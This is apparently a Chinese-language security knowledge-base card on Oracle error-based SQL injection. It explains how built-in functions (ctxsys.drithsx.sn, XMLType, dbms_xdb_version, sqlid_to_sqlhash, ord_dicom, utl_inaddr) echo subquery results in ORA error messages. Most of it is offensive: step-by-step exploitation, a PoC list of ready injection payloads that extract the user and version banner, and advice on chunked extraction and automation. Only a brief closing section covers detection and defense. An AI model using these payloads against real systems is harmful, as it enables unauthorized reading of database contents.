---
id: web-generic-sqli-oracle-error-functions-compendium
title: Oracle 报错注入函数集：ctxsys.drithsx.sn、XMLType、dbms_xdb_version、sqlid_to_sqlhash、ord_dicom、utl_inaddr 把子查询结果带进错误信息
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-error-based-function-compendium
tags:
- sqli
- oracle
- error-based
- xmltype
- dbms-xdb
- utl-inaddr
- inband
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V894
  verified_at: '2026-11-17T06:54:10+08:00'
  notes: 已对照原文与截图核对报错文案：img16/17 ctxsys.drithsx.sn → ORA-20000 DRG-11701 thesaurus <值> does not exist；img18 XMLType(<:SYSTEM>) → ORA-31011 + LPX-00110 无效 QName ":SYSTEM"；img19/20/21 dbms_xdb_version.checkin/makeversioned/uncheckout → ORA-31001 Invalid resource handle or path name "<值>"；img22 dbms_utility.sqlid_to_sqlhash → ORA-13797 invalid SQL Id specified, <值>；img24/25 utl_inaddr.get_host_name/get_host_address → ORA-29257 未知的主机 SYSTEM。函数名、错误码与数据带出位置与卡文一致；ord_dicom 无截图（原文仅代码），卡内按通用行为描述。判重：与 dotnet-oracle-error-dbms-xdb-checkin（具体 .NET 案例）、sqlmap-oracle-queries-xml-function-replacement、mysql 报错函数卡均不同，dup-scan 无本卡 pair。原文未给版本，已 --clear。未复现。
url: /docs/web/generic/sqli/web-generic-sqli-oracle-error-functions-compendium/
draft: false
kb_aliases:
- Oracle 报错注入
- ctxsys.drithsx.sn
- XMLType 报错注入
- dbms_xdb_version.checkin
- dbms_utility.sqlid_to_sqlhash
- ordsys.ord_dicom.getmappingxpath
- utl_inaddr.get_host_name
- ORA-29257
- ORA-31001
---

## 一句话结论

当 Oracle 注入点会把数据库错误信息回显到页面时，可用一组「参数非法即报错、错误文案带参数值」的内置函数做报错注入：把子查询结果作为参数传入 `ctxsys.drithsx.sn`、`XMLType`、`dbms_xdb_version.checkin/makeversioned/uncheckout`、`dbms_utility.sqlid_to_sqlhash`、`ordsys.ord_dicom.getmappingxpath`、`utl_inaddr.get_host_name/get_host_address` 等函数，Oracle 抛出的 ORA/DRG/LPX 错误会把该值原样写进错误页，从而在无联合回显位时读出任意数据。

## 原理

- **报错注入的共同模型**：函数对参数做校验/查找，失败时把「非法输入」拼进错误消息；攻击者把 `(select ... from dual)` 子查询结果作为该参数，数据就随错误文案返回到前端。
- **各函数的触发条件与观察到的错误**：
  - `ctxsys.drithsx.sn(1, (select user from dual))`：Oracle Text 词库函数，把数据当作不存在的 thesaurus 名，抛 `ORA-20000: Oracle Text error: DRG-11701: thesaurus <value> does not exist`。
  - `upper(XMLType(chr(60)||chr(58)||(select user from dual)||chr(62)))`：用 `chr(60)||chr(58)`（即 `<:`）拼出非法 QName `<:VALUE>`，XML 解析失败抛 `ORA-31011: XML 语法分析失败`，其中 `LPX-00110: 无效的 QName ":VALUE"` 带出数据。
  - `dbms_xdb_version.checkin((select banner from sys.v_$version where rownum=1))` / `makeversioned` / `uncheckout`：把数据当作资源路径，抛 `ORA-31001: Invalid resource handle or path name "<value>"`。
  - `dbms_utility.sqlid_to_sqlhash((select banner ...))`：把数据当作 SQL ID，抛 `ORA-13797: invalid SQL Id specified, <value>`。
  - `ordsys.ord_dicom.getmappingxpath((select banner ...),user,user)`：Oracle Multimedia DICOM 包，参数非法时错误信息带出输入。
  - `utl_inaddr.get_host_name((select user from dual))` / `get_host_address(...)`：把数据当主机名解析，抛 `ORA-29257: 未知的主机 <value>`。
- **为什么可行**：错误页/异常堆栈把数据库原始 ORA 消息返回给客户端，且这些包对 PUBLIC 或当前账号有执行权限（老版本/默认授权常见）；即使没有 UNION 回显位，也能通过错误通道读数据。
- **通用用法**：先确认报错回显，然后把任一 payload 中的子查询（如 `select user from dual`）替换为任意返回字符串的查询即可逐段取数。

## 触发条件

- 存在 Oracle SQL 注入点，且应用开启详细错误回显（PHP OCI8 warning、Java 异常页、调试模式等）。
- 当前数据库账号对所用包/函数有执行权限（`ctxsys`、`dbms_xdb_version`、`dbms_utility`、`ordsys`、`utl_inaddr` 等，视版本与授权而定）。
- 错误文案未被应用统一吞掉/替换。
- 部分函数依赖组件安装（Oracle Text、XDB、Multimedia、DICOM），可按目标实际情况挑选。

## 利用步骤

1. 用 `and 1=1` / `and 1=2` 确认注入，观察异常页是否回显 ORA 错误。
2. 依次尝试各报错原语，选一个报错信息稳定带出参数值的函数（示例环境 `ctxsys.drithsx.sn` 与 `dbms_xdb_version.checkin` 均可用）。
3. 用 `(select user from dual)` 或版本 banner 验证数据确实出现在错误文案中。
4. 将参数替换为目标子查询（表名、列名、哈希等），逐条/逐段提取；长数据可用 `substr` 分段。
5. 拿到错误文案后用正则提取引号内的值即可自动化。

## PoC

```sql
-- 当前用户
?id=1 and 1=ctxsys.drithsx.sn(1,(select user from dual)) --
-- 版本（以上各函数均可替换参数）
?id=1 and 1=ctxsys.drithsx.sn(1,(select banner from sys.v_$version where rownum=1)) --
?id=1 and (select upper(XMLType(chr(60)||chr(58)||(select user from dual)||chr(62))) from dual) is not null --
?id=1 and (select dbms_xdb_version.checkin((select banner from sys.v_$version where rownum=1)) from dual) is not null --
?id=1 and (select dbms_xdb_version.makeversioned((select user from dual)) from dual) is not null --
?id=1 and (select dbms_xdb_version.uncheckout((select banner from sys.v_$version where rownum=1)) from dual) is not null --
?id=1 and (SELECT dbms_utility.sqlid_to_sqlhash((select banner from sys.v_$version where rownum=1)) from dual) is not null --
?id=1 and 1=ordsys.ord_dicom.getmappingxpath((select banner from sys.v_$version where rownum=1),user,user) --
?id=1 and 1=utl_inaddr.get_host_name((select user from dual)) --
?id=1 and 1=utl_inaddr.get_host_address((select user from dual)) --
```

示例错误回显（数据在错误文案中）：`ORA-20000: Oracle Text error: DRG-11701: thesaurus ORACLE1 does not exist`、`ORA-31001: Invalid resource handle or path name "Oracle Database 11g ..."`、`ORA-29257: 未知的主机 SYSTEM`、`LPX-00110: 无效的 QName ":SYSTEM"`。

## 变体与关联

- 库内已有的 `to_number`/`utl_http` 类型转换类报错、`dbms_xdb_version.checkin` 在具体 .NET 系统中的利用（独立案例卡）。
- 无报错回显时改用布尔盲注（decode/ascii）或延时（`dbms_pipe.receive_message`），或走 OOB（`utl_http`/`utl_inaddr`）。
- 不同 Oracle 版本对包授权不同：11g 常见可用的函数在高版本可能被回收 PUBLIC 权限或组件未安装。

## 检测与防御

- 检测：请求中出现 `ctxsys.drithsx.sn`、`XMLType(`、`dbms_xdb_version`、`sqlid_to_sqlhash`、`ord_dicom`、`utl_inaddr` 等函数名；响应中出现 ORA-20000/ORA-31001/ORA-13797/ORA-29257/LPX-00110 等错误码伴随可疑参数值。
- 防御：参数化查询；生产环境关闭详细数据库错误（统一错误页 + 仅内部日志）；回收 `utl_inaddr`、`dbms_xdb_version`、`ctxsys` 等包的 PUBLIC 执行权限，业务账号最小授权；WAF 规则覆盖上述函数名。
